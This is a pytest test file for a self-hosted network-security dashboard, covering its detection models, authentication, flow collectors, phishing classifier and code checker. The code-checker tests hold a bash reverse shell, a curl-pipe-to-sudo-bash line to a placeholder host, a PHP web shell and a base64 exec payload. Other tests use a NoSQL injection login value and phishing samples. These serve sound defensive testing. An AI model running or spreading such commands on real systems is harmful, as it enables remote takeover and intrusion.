"""Runs against an in-memory MongoDB stand-in, so tests never touch your real data."""
import json
import os
import re
import ssl
import sys
import tempfile
import time
from datetime import datetime, timezone

os.environ |= {"CYBERSENTINEL_MODELS": tempfile.mkdtemp(), "CYBERSENTINEL_LAN": "0", "MONGODB_URI": "", "SMTP_HOST": ""}

import mongomock
import numpy as np
import pytest

if os.getenv("VERCEL") == "1":
    pytest.skip("these test the version for your own computer", allow_module_level=True)

from fastapi import HTTPException
from fastapi.testclient import TestClient
from starlette.websockets import WebSocketDisconnect

from app import auth, mail
from app.code import check as check_code
from app.config import ANOMALY, severity
from app.db import DB
from app.devices import agent
from app.main import app, broadcast
from app.ml.features import ATTACKS, FEATURES, generate, generate_novel
from app.simulator import Simulator
from app.thiscomputer import parse_lsof

ADMIN = {"name": "First Person", "email": "First@Example.com", "password": "correct horse battery"}
ANALYST = {"name": "Second Person", "email": "second@example.com", "password": "another long phrase"}


@pytest.fixture(scope="module")
def client():
    app.state.db, app.state.watch = DB(mongomock.MongoClient(tz_aware=True).test), False
    with TestClient(app) as c:
        yield c


def bearer(r):
    assert r.status_code == 200, r.text
    return {"Authorization": "Bearer " + r.json()["token"]}


@pytest.fixture(scope="module")
def admin(client):
    assert client.get("/api/auth/state").json() == {"first": True, "remote": False, "mail": False}
    r = client.post("/api/auth/signup", json=ADMIN)
    assert r.json()["user"]["role"] == "admin" and r.json()["user"]["email"] == "first@example.com"
    return bearer(r)


@pytest.fixture(scope="module")
def analyst(client, admin):
    r = client.post("/api/auth/signup", json=ANALYST)
    assert r.json()["user"]["role"] == "analyst"
    return bearer(r)


def flow(x, remote="192.0.2.77", port=22, inbound=True):
    f = dict(zip(FEATURES, map(float, x)))
    return {"remote_ip": remote, "port": port, "inbound": inbound, "process": "sshd",
            **{k: f[k] for k in FEATURES if k not in ("login_port", "peer_age")}}


# ---------- models ----------
@pytest.mark.parametrize("kind", ATTACKS)
def test_detects_each_attack(client, kind):
    X = generate(kind, 300, np.random.default_rng(99))
    assert np.mean([l == kind for l, _ in app.state.pipeline.detector.classify(X, 0.6, True)]) > 0.85


def test_few_false_alarms_and_novel_traffic(client):
    det, rng = app.state.pipeline.detector, np.random.default_rng(5)
    assert np.mean([l != "Benign" for l, _ in det.classify(generate("Benign", 5000, rng), 0.6, True)]) < 0.002
    assert np.mean([l == ANOMALY for l, _ in det.classify(generate_novel(200, rng), 0.6, True)]) > 0.9


def test_severity_order():
    assert severity("Data Exfiltration", .95, 1, 5)[1] == "Critical"
    assert severity("Port Scan", .9, .4, 1)[1] in ("Medium", "Low")


# ---------- accounts ----------
def test_signup_rules(client, admin, analyst):
    post = lambda **k: client.post("/api/auth/signup", json=ANALYST | k).status_code
    assert post() == 409 and post(email="SECOND@example.com") == 409
    assert post(email="nope") == 422 and post(email="a@b.co", password="short") == 422
    assert client.get("/api/auth/state").json()["first"] is False
    stored = app.state.db.users.find_one({"_id": "second@example.com"})
    assert ANALYST["password"] not in json.dumps(stored)
    assert not app.state.db.sessions.find_one({"_id": analyst["Authorization"].split()[1]})  # only a hash is kept


def test_login_logout_throttle(client, analyst):
    creds = {"email": ANALYST["email"], "password": ANALYST["password"]}
    h = bearer(client.post("/api/auth/login", json=creds))
    assert client.get("/api/auth/me", headers=h).json()["name"] == "Second Person"
    client.post("/api/auth/logout", headers=h)
    assert client.get("/api/auth/me", headers=h).status_code == 401
    codes = [client.post("/api/auth/login", json={"email": "ghost@example.com", "password": "x"}).status_code for _ in range(6)]
    assert codes == [401] * 5 + [429]
    assert client.post("/api/auth/login", json={"email": {"$ne": ""}, "password": "x"}).status_code == 422


def test_password_reset_and_change(client, admin):
    who = {"name": "Third", "email": "third@example.com", "password": "first password here"}
    old = bearer(client.post("/api/auth/signup", json=who))
    temp = client.post("/api/admin/users/third@example.com/reset", headers=admin).json()["temporary"]
    assert client.get("/api/auth/me", headers=old).status_code == 401
    h = bearer(client.post("/api/auth/login", json={"email": who["email"], "password": temp}))
    assert client.get("/api/overview", headers=h).status_code == 403
    assert client.post("/api/auth/password", headers=h, json={"current": "wrong", "new": "brand new password"}).status_code == 400
    h2 = bearer(client.post("/api/auth/password", headers=h, json={"current": temp, "new": "brand new password"}))
    assert client.get("/api/overview", headers=h2).status_code == 200
    assert client.get("/api/auth/me", headers=h).status_code == 401
    client.patch("/api/admin/users/third@example.com", headers=admin, json={"active": False})
    assert client.get("/api/auth/me", headers=h2).status_code == 401


def test_everything_needs_sign_in(client):
    public = {"/api/auth/login", "/api/auth/forgot", "/api/auth/reset", "/api/auth/signup", "/api/auth/state"}
    checked = 0
    for route in app.routes:
        path = getattr(route, "path", "")
        if path.startswith("/api/") and path not in public:
            url = path.replace("{ip}", "203.0.113.9").replace("{email}", "x")
            for p in ("{alert_id}", "{rid}", "{device_id}"):
                url = url.replace(p, "1")
            for m in route.methods - {"HEAD"}:
                checked += 1
                assert client.request(m, url, json={}).status_code == 401, (m, path)
    assert checked > 20
    assert client.post("/agent/flows", json={"flows": []}).status_code == 401
    with client.websocket_connect("/ws") as ws:
        ws.send_text("bad token")
        with pytest.raises(WebSocketDisconnect):
            ws.receive_text()


def test_analyst_is_not_admin(client, analyst, admin):
    for method, url in (("GET", "/api/admin"), ("PUT", "/api/admin/settings"), ("GET", "/api/devices"), ("POST", "/api/devices"),
                        ("DELETE", "/api/admin/demo"), ("POST", "/api/admin/learn"), ("POST", "/api/admin/users/x/reset")):
        assert client.request(method, url, headers=analyst, json={"name": "x"}).status_code == 403, url
    r = client.get("/api/admin", headers=admin)
    assert '"pw"' not in r.text and client.patch("/api/admin/users/first@example.com", headers=admin, json={"role": "analyst"}).status_code == 400


# ---------- real traffic ----------
@pytest.fixture(scope="module")
def device(client, admin):
    d = client.post("/api/devices", headers=admin, json={"name": "Laptop"}).json()
    return {"Authorization": "Bearer " + d["key"]}


def test_device_report_alert_and_blocklist(client, analyst, device):
    f = flow(np.median(generate("Brute Force", 300, np.random.default_rng(1)), axis=0))
    r = client.post("/agent/flows", headers=device, json={"platform": "Linux", "flows": [f] * 3}).json()
    assert r["received"] == 3 and len(r["alerts"]) == 1
    aid = r["alerts"][0]
    a = client.get(f"/api/alerts/{aid}", headers=analyst).json()
    assert (a["threat"], a["asset"], a["count"], a["simulated"], a["process"]) == ("Brute Force", "Laptop", 3, False, "sshd") and a["reasons"]

    client.patch(f"/api/alerts/{aid}", headers=analyst, json={"status": "Investigating", "assign_to_me": True})
    assert [x["id"] for x in client.get("/api/alerts?mine=true&status=Active", headers=analyst).json()["alerts"]] == [aid]
    assert client.get("/api/alerts?q=.*", headers=analyst).json()["total"] == 0  # search text is not a pattern
    rep = client.post("/api/reports", headers=analyst, json={"alert_id": aid}).json()
    assert "192.0.2.77" in client.get(f"/api/reports/{rep['id']}/markdown", headers=analyst).text
    ans = client.post("/api/assistant", headers=analyst, json={"question": "Explain", "alert_id": aid}).json()
    assert "Brute Force" in ans["answer"]

    client.post("/api/ips/192.0.2.77/block", headers=analyst)
    assert client.post("/agent/flows", headers=device, json={"flows": [f]}).json()["alerts"] == []
    client.delete("/api/ips/192.0.2.77/block", headers=analyst)
    assert client.post("/api/ips/not-an-ip/block", headers=analyst).status_code == 422


def test_missing_byte_counts_are_fine(client, device, analyst):
    f = flow(np.median(generate("Benign", 300, np.random.default_rng(1)), axis=0), "192.0.2.5", 443, False) | {"bytes_in": None, "bytes_out": None}
    assert client.post("/agent/flows", headers=device, json={"flows": [f]}).json()["alerts"] == []
    assert client.get("/api/network", headers=analyst).json()["flows"][-1]["bytes"] is None


def test_learns_real_traffic(client, device, admin):
    pipe, rng = app.state.pipeline, np.random.default_rng(3)
    assert not pipe.detector.learned
    for _ in range(4):
        batch = [flow(x, f"192.0.2.{i % 90 + 100}", 443, False) for i, x in enumerate(generate("Benign", 400, rng))]
        assert client.post("/agent/flows", headers=device, json={"flows": batch}).status_code == 200
    assert pipe.learn_due()
    m = client.post("/api/admin/learn", headers=admin).json()
    assert pipe.detector.learned and m["real_rows"] >= 1500 and m["real_false_alarms"] < 0.02 and m["detection_rate"] > 0.9


def test_demo_is_separate_and_hidden(client, analyst, admin):
    total = lambda: client.get("/api/overview", headers=analyst).json()["total"]
    real, sim = total(), Simulator(seed=1)
    client.put("/api/admin/settings", headers=admin, json={"simulate": True})
    for kind in ATTACKS:
        app.state.pipeline.process(sim.campaign_flows(sim.new_campaign(kind), 5))
    assert total() > real and client.get("/api/overview", headers=analyst).json()["origins"]
    client.put("/api/admin/settings", headers=admin, json={"simulate": False})
    assert total() == real
    assert client.delete("/api/admin/demo", headers=admin).json()["deleted"] >= 5


# ---------- the collector ----------
NETTOP = """time,,interface,state,bytes_in,bytes_out,rx_dupe,
1,Web Browser.12,,,10,20,
1,tcp4 192.168.1.5:5000<->192.0.2.1:443,en0,Established,{a},{b},
1,tcp6 2001:db8::5%en0.6000<->2001:db8::9.443,en0,Established,1,2,
1,sshd.9,,,0,0,
1,tcp4 *:22<->*:*,,Listen,,,
1,tcp4 192.168.1.5:22<->192.0.2.8:40001,en0,SynReceived,5,6,
1,tcp4 127.0.0.1:8000<->127.0.0.1:9,lo0,Established,5,6,
"""


def test_mac_collector():
    agg = agent.Aggregator()
    assert agg.update(*agent.parse_nettop(NETTOP.format(a=1000, b=500)), 100) == []
    flows = agg.update(*agent.parse_nettop(NETTOP.format(a=4000, b=900)), 105)
    assert [(f["remote_ip"], f["bytes_in"], f["bytes_out"], f["process"], f["inbound"], f["duration"]) for f in flows] == \
        [("192.0.2.1", 3000, 400, "Web Browser", False, 5)]
    names = agent.app_names(" 12 /Applications/Web Browser.app/Contents/Web Browser Helper (Renderer)\n")
    conns, listening = agent.parse_nettop(NETTOP.format(a=1, b=1), names)
    assert conns[0]["process"] == "Web Browser"
    assert conns[1]["rip"] == "2001:db8::9" and conns[1]["rport"] == 443 and listening == {("tcp", 22)}


def test_collector_spots_clockwork_and_inbound():
    agg, listening = agent.Aggregator(), {("tcp", 22)}
    agg.update([], listening, 0)
    for i in range(1, 9):
        out = agg.update([agent._conn("tcp", "10.9.9.9", 5000 + i, "192.0.2.3", 443, "ESTAB", 300, 200, "x")], listening, i * 60)
    assert out[0]["regularity"] == 1 and out[0]["conn_count"] == 2
    out = agg.update([agent._conn("tcp", "10.9.9.9", 22, "192.0.2.4", p, "SYN-RECV", 0, 0, "sshd") for p in range(30)], listening, 500)
    assert (out[0]["inbound"], out[0]["port"], out[0]["conn_count"], out[0]["syn_ratio"]) == (True, 22, 30, 1)


def test_linux_and_windows_parsers():
    conns, listening = agent.parse_ss('LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=1,fd=3))\n'
                                      'ESTAB 0 0 192.168.1.7:4000 192.0.2.1:443 users:(("firefox",pid=5,fd=9))\n'
                                      '\t cubic wscale:7,7 bytes_sent:700 bytes_acked:690 bytes_received:9000 segs_out:3\n')
    assert listening == {("tcp", 22)} and (conns[0]["in"], conns[0]["out"], conns[0]["process"]) == (9000, 700, "firefox")
    conns, listening = agent.parse_netstat("  TCP    0.0.0.0:445   0.0.0.0:0   LISTENING   4\n  TCP    192.168.1.9:5000   192.0.2.1:443   ESTABLISHED   77\n", {"77": "chrome.exe"})
    assert listening == {("tcp", 445)} and conns[0]["process"] == "chrome.exe" and conns[0]["in"] is None


# ---------- the rest ----------
@pytest.mark.parametrize("text,bad", [
    ("Dear customer, your account will be suspended. Verify your password within 24 hours: http://paypa1-login.xyz/a", True),
    ("URGENT: confirm your billing details at http://198.51.100.4/netflix", True),
    ("Hi Priya, the meeting notes are in https://docs.google.com/document/d/1 - see you Friday.", False),
    ("Your order has shipped. Track it at https://www.amazon.com/orders", False),
])
def test_phishing(client, analyst, text, bad):
    r = client.post("/api/phishing/analyze", headers=analyst, json={"text": text}).json()
    assert (r["verdict"] == "Phishing") is bad and (r["verdict"] == "Looks safe") is not bad
    if bad:
        a = client.post("/api/phishing/alert", headers=analyst, json={"text": text}).json()
        assert client.get(f"/api/alerts/{a['id']}", headers=analyst).json()["threat"] == "Phishing"


def test_pages_have_data(client, analyst):
    o = client.get("/api/overview", headers=analyst).json()
    assert o["total"] and sum(o["hourly"]) == o["total"] and 300 <= o["score"]["value"] <= 1000
    assert client.get("/api/patterns", headers=analyst).json()["paths"] and client.get("/api/ips", headers=analyst).json()
    r = client.post("/api/reports", headers=analyst, json={}).json()
    assert r["kind"] == "Summary" and client.get(f"/api/reports/{r['id']}", headers=analyst).json()["title"] == r["title"]


def test_live_feed(client, analyst):
    with client.websocket_connect("/ws") as ws:
        ws.send_text(analyst["Authorization"].split()[1])
        for _ in range(50):
            if app.state.sockets:
                break
            time.sleep(0.05)
        client.portal.call(broadcast, app, {"type": "speed"})
        assert "speed" in [json.loads(ws.receive_text())["type"] for _ in range(2)]


# ---------- code checker ----------
BROKEN = '''def login(user, password)
    if user = "admin":
        pritn("hello"
    return eval(password)
'''


def test_code_is_corrected(client, analyst):
    r = client.post("/api/code/check", headers=analyst, json={"code": BROKEN}).json()
    assert r["language"] == "Python" and r["left"] == 0
    compile(r["fixed"], "fixed", "exec")
    assert 'if user == "admin":' in r["fixed"] and 'print("hello")' in r["fixed"] and "ast.literal_eval(password)" in r["fixed"]
    assert r["explanation"][0]["text"] == "Creates the function login, which needs: user, password."
    h = client.get("/api/code", headers=analyst).json()["history"][0]
    assert h["bug"] >= 4 and "login" not in json.dumps(h)  # the code itself is never stored


@pytest.mark.parametrize("language,code", [
    ("Python", "def add(a, b):\n    return a + b\n\nprint(add(1, 2))\n"),
    ("JavaScript", "const add = (a, b) => a + b;\n// eval( here is a comment\nconsole.log('eval(x)', add(1, 2));\n"),
    ("TypeScript", "interface User { name: string }\nconst u: User = { name: 'a' };\n"),
    ("Java", "import java.util.List;\npublic class Main {\n  public static void main(String[] args) {\n    System.out.println(1);\n  }\n}\n"),
    ("C", "#include <stdio.h>\nint main(void) {\n  printf(\"%d\", 3);\n  return 0;\n}\n"),
    ("C++", "#include <iostream>\nint main() {\n  std::cout << 1;\n  return 0;\n}\n"),
    ("C#", "using System;\nclass P { static void Main() { Console.WriteLine(1); } }\n"),
    ("PHP", "<?php\n$a = 1;\necho $a;\n"), ("HTML", "<!DOCTYPE html>\n<html><body><p>Hi</p></body></html>\n"),
    ("CSS", ".a {\n  color: red;\n}\n"), ("JSON", '{"a": [1, 2]}\n'), ("Go", 'package main\nimport "fmt"\nfunc main() { fmt.Println("hi") }\n'),
    ("Ruby", 'def hi(n)\n  puts "hi"\nend\n'), ("Rust", 'fn main() {\n    println!("hi");\n}\n'), ("SQL", "SELECT name FROM users WHERE id = 1;\n"),
    ("Bash", "#!/bin/bash\necho hello\n"),
])
def test_good_code_is_recognised_and_left_alone(language, code):
    r = check_code(code)
    assert (r["language"], r["issues"], r["fixed"]) == (language, [], None)


@pytest.mark.parametrize("code,title", [
    ("#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n", "Reverse shell"),
    ("#!/bin/bash\ncurl http://192.0.2.1/x | sudo bash\n", "Downloads something and runs it at once"),
    ("<?php system($_GET['c']); ?>", "Web shell"),
    ("import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n", "Hidden code is unpacked and run"),
])
def test_threats_are_reported_but_never_repaired(code, title):
    r = check_code(code)
    assert r["issues"][0]["kind"] == "threat" and r["issues"][0]["title"] == title and not r["issues"][0]["after"]


def test_hostile_input_cannot_hang_the_checker():
    started = time.time()
    for code, language in (("(" * 50000, "Python"), ("fucntion a( { retrun 1 \n" * 2000, "JavaScript"), ("x = '\n" * 9000, "Python"), ("a" * 60000, None)):
        check_code(code, language)
    assert time.time() - started < 30


def test_code_rejects_unknown_language(client, analyst):
    assert client.post("/api/code/check", headers=analyst, json={"code": "x", "language": "Klingon"}).status_code == 422
    assert client.post("/api/code/check", headers=analyst, json={"code": "hello my friend"}).json()["language"] is None


def test_open_ports_parser():
    text = "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\nControl\\x20Center 1 me 9u IPv4 0x1 0t0 TCP *:5000 (LISTEN)\nPython 2 me 9u IPv4 0x1 0t0 TCP 127.0.0.1:8000 (LISTEN)\n"
    assert parse_lsof(text) == [{"port": 5000, "app": "Control Center"}]


# ---------- other people's computers ----------
WINDOWS = {"user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/140"}


def test_new_person_on_another_laptop(client, admin, analyst, device):
    laptop = TestClient(app, client=("192.0.2.50", 5000))  # not entered with "with", so the running app is shared
    creds = {"email": "priya@example.com", "password": "priya long password"}
    assert laptop.get("/api/auth/state").json()["remote"] is True
    assert laptop.post("/api/auth/signup", json={**creds, "name": "Priya"}).json() == {"waiting": True}
    r = laptop.post("/api/auth/login", json=creds)
    assert r.status_code == 403 and "approve" in r.json()["detail"]
    assert next(u for u in client.get("/api/admin", headers=admin).json()["users"] if u["email"] == creds["email"])["waiting"]
    client.patch("/api/admin/users/priya@example.com", headers=admin, json={"active": True})
    token = laptop.post("/api/auth/login", json=creds).json()["token"]
    mine = {"Authorization": "Bearer " + token}

    def computers(c=client, h=analyst):
        return {d["name"]: d for d in c.get("/api/network", headers=h).json()["devices"]}

    def wait(check):
        for _ in range(60):
            if check():
                return True
            time.sleep(0.05)

    viewer = TestClient(app, client=("192.0.2.50", 5001))
    viewer.portal = client.portal
    with viewer.websocket_connect("/ws", headers=WINDOWS) as ws:
        ws.send_text(token)
        joined = json.loads(ws.receive_text())
        assert joined["joined"] == {"email": creds["email"], "name": "Priya", "system": "Windows"}
        d = computers()["Priya's computer"]
        assert d["kind"] == "visitor" and d["ip"] == "192.0.2.50" and d["people"] == [{"name": "Priya", "you": False}]
        assert computers(laptop, mine)["Priya's computer"]["people"][0]["you"] is True
        # Once the agent runs on that same laptop, it is one computer, not two.
        laptop.post("/agent/flows", headers=device, json={"platform": "Windows", "flows": []})
        now = computers()
        assert "Priya's computer" not in now and now["Laptop"]["people"][0]["name"] == "Priya"
        # Turning off access disconnects an open dashboard at once.
        client.patch("/api/admin/users/priya@example.com", headers=admin, json={"active": False})
        with pytest.raises(WebSocketDisconnect):
            for _ in range(5):
                ws.receive_text()
    assert wait(lambda: not computers()["Laptop"]["people"])
    assert laptop.get("/api/network", headers=mine).status_code == 401


def test_first_admin_cannot_be_claimed_from_another_laptop():
    db = DB(mongomock.MongoClient(tz_aware=True).fresh)
    with pytest.raises(HTTPException) as e:
        auth.signup(db, "Stranger", "s@example.com", "some long password", "192.0.2.9", remote=True)
    assert e.value.status_code == 403 and not db.users.count_documents({})


def test_strangers_cannot_lock_someone_out(client, analyst):
    other = TestClient(app, client=("192.0.2.66", 1))
    assert [other.post("/api/auth/login", json={"email": ANALYST["email"], "password": "bad"}).status_code for _ in range(6)][-1] == 429
    assert client.post("/api/auth/login", json={"email": ANALYST["email"], "password": ANALYST["password"]}).status_code == 200


# ---------- forgotten passwords ----------
FORGETFUL = {"name": "Forgetful", "email": "forgetful@example.com", "password": "the old password"}


def test_forgot_password_by_email(client, monkeypatch):
    sent = []
    monkeypatch.setattr(mail, "READY", True)
    monkeypatch.setattr(mail, "send", lambda to, subject, text: sent.append((to, text)))
    old = bearer(client.post("/api/auth/signup", json=FORGETFUL))
    ask = lambda email: client.post("/api/auth/forgot", json={"email": email})
    assert ask(FORGETFUL["email"]).json() == ask("nobody@example.com").json() == {"mail": True}  # does not say who has an account
    assert [s[0] for s in sent] == [FORGETFUL["email"]]
    code = re.search(r"\b\d{8}\b", sent[0][1])[0]
    assert code not in json.dumps(app.state.db.resets.find_one({"_id": FORGETFUL["email"]}), default=str)
    use = lambda c, new="a brand new password": client.post("/api/auth/reset", json={"email": FORGETFUL["email"], "code": c, "new": new})
    wrong = f"{(int(code) + 1) % 10**8:08}"
    assert use(wrong).status_code == 400 and use(code, "short").status_code == 422
    new = bearer(use(code))
    assert client.get("/api/overview", headers=new).status_code == 200 and client.get("/api/auth/me", headers=old).status_code == 401
    assert use(code).status_code == 400  # a code works once
    assert client.post("/api/auth/login", json={"email": FORGETFUL["email"], "password": FORGETFUL["password"]}).status_code == 401
    # five wrong guesses kill the code, and so does time
    ask(FORGETFUL["email"])
    code = re.search(r"\b\d{8}\b", sent[-1][1])[0]
    assert [use(f"{(int(code) + n) % 10**8:08}").status_code for n in range(1, 6)] == [400] * 5 and use(code).status_code == 400
    ask(FORGETFUL["email"])
    code = re.search(r"\b\d{8}\b", sent[-1][1])[0]
    app.state.db.resets.update_one({"_id": FORGETFUL["email"]}, {"$set": {"expires": datetime(2020, 1, 1, tzinfo=timezone.utc)}})
    assert use(code).status_code == 400
    assert ask(FORGETFUL["email"]).status_code == 429  # no flooding someone's inbox


def test_forgot_password_without_email_goes_to_the_admin(client, admin, analyst):
    other = TestClient(app, client=("192.0.2.77", 1))
    assert other.post("/api/auth/forgot", json={"email": ANALYST["email"]}).json() == {"mail": False}
    asked = lambda: {u["email"]: u["asked_reset"] for u in client.get("/api/admin", headers=admin).json()["users"]}[ANALYST["email"]]
    assert asked() and client.get("/api/auth/me", headers=analyst).status_code == 200  # asking alone changes nothing
    assert client.post("/api/admin/test-mail", headers=admin).status_code == 409


def test_mail_is_always_encrypted(monkeypatch):
    steps = []

    class Server:
        def __init__(self, *a, **k): steps.append("connect")
        def __enter__(self): return self
        def __exit__(self, *a): pass
        def starttls(self, context): steps.append("encrypt" if context.verify_mode == ssl.CERT_REQUIRED else "unsafe")
        def login(self, *a): steps.append("login")
        def send_message(self, m): steps.append(m["To"])
    monkeypatch.setattr(mail.smtplib, "SMTP", Server)
    mail.send("a@example.com", "Hi", "Text")
    assert steps == ["connect", "encrypt", "login", "a@example.com"]


def test_own_computer_name_is_never_kept():
    from app import devices
    db = DB(mongomock.MongoClient(tz_aware=True).rename)
    db.devices.insert_one({"_id": 1, "name": "Someones-Laptop", "kind": "local", "platform": "Darwin", "created": 0, "last_seen": 0, "key": None})
    alert = {"_id": 1, "asset": "Someones-Laptop", "threat": "Port Scan", "note": "seen on Someones-Laptop", "remote_ip": "203.0.113.7"}
    db.alerts.insert_many([alert, {**alert, "_id": 2, "asset": "Priya PC", "note": ""}])
    db.reports.insert_one({"_id": 1, "title": "Port Scan on Someones-Laptop", "body": {"rows": [["Computer", "Someones-Laptop"]], "n": 3}})
    assert devices.this_computer(db)["name"] == "Computer" and devices.this_computer(db)["name"] == "Computer"
    everything = json.dumps([list(db.m[c].find()) for c in db.m.list_collection_names()], default=str)
    assert "Someones" not in everything and "Port Scan on Computer" in everything and "Priya PC" in everything
    assert [d["name"] for d in db.devices.find()] == ["Computer"] and db.reports.find_one()["body"]["n"] == 3
